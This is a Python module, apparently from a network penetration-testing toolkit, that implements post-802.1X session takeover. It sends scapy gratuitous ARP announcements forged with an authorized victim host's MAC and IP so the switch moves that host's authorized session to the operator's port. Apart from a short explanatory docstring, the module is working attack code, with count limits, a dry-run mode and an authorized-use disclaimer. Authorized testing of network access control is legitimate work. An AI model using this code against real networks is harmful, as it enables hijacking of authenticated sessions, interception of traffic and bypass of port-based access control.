"""Post-authentication session takeover: announce an authorized host's address from another port.

Once a supplicant is authorized, the port it sits on carries traffic for that supplicant's MAC.
If the host goes quiet and another device on the same segment starts sending with the same MAC
and IP, the switch may learn that MAC on the new port and keep forwarding to it, and hosts may
move the IP binding to the new port. The authorization stays with the port, not with the host.

This module sends that takeover from the operator's port: gratuitous ARP announcements whose
Ethernet and ARP sender fields are the authorized host's MAC and IP. It does not authenticate,
does not change the operator's own MAC, and does not decide whether the port's authorization is
still in force. The effect is observed on the switch (the MAC address table entry for the victim
MAC, and the port's authorization state), not by this module.

Intended only for networks you own or are explicitly authorized to test.
"""

from __future__ import annotations

import threading
from collections.abc import Callable
from dataclasses import dataclass, replace
from typing import Any

from scapy.all import sendp

from macabre.attacks.arp_spoofing import parse_ipv4
from macabre.attacks.common import normalize_unicast_mac
from macabre.attacks.gratuitous_arp_spoofing import build_gratuitous_arp

MAX_COUNT = 20
MAX_INTERVAL_SECONDS = 10.0


@dataclass(frozen=True)
class SessionTakeoverConfig:
    iface: str                    # operator interface, on the segment with the authenticated port
    victim_mac: str               # MAC of the authorized host whose session is taken (required)
    victim_ip: str                # IPv4 address of that host (required)
    count: int = 3                # announcements to send
    interval: float = 1.0         # seconds between announcements
    dry_run: bool = False         # build announcements but do not send them

    def __post_init__(self) -> None:
        normalize_unicast_mac(self.victim_mac)
        parse_ipv4(self.victim_ip, "victim IP")
        if not 1 <= self.count <= MAX_COUNT:
            raise ValueError(f"The count must be between 1 and {MAX_COUNT}.")
        if not 0 < self.interval <= MAX_INTERVAL_SECONDS:
            raise ValueError(f"The interval must be between 0 and {MAX_INTERVAL_SECONDS:g} seconds.")


@dataclass
class SessionTakeoverStats:
    frames: int = 0
    victim_mac: str = ""
    status: str = ""


def run_session_takeover(
    config: SessionTakeoverConfig,
    stop_event: threading.Event,
    on_progress: Callable[[SessionTakeoverStats], None],
    send: Callable[..., Any] | None = None,
) -> SessionTakeoverStats:
    """Send `count` announcements carrying the victim's MAC and IP, unless `stop_event` is set."""
    send = send or sendp
    mac = normalize_unicast_mac(config.victim_mac)
    ip = parse_ipv4(config.victim_ip, "victim IP")

    if config.dry_run:
        stats = SessionTakeoverStats(
            victim_mac=mac,
            status=(
                f"Dry run: would send {config.count} gratuitous ARP announcements as {mac} / {ip}. Nothing sent."
            ),
        )
        on_progress(replace(stats))
        return stats

    stats = SessionTakeoverStats(victim_mac=mac)
    while not stop_event.is_set() and stats.frames < config.count:
        send(build_gratuitous_arp(mac, ip), iface=config.iface, verbose=False)
        stats.frames += 1
        on_progress(replace(stats))
        stop_event.wait(config.interval)
    stats.status = (
        f"Sent {stats.frames} announcement(s) as {mac} / {ip}. "
        "Check the switch's MAC table for the victim MAC and the port it is learned on."
    )
    on_progress(replace(stats))
    return stats
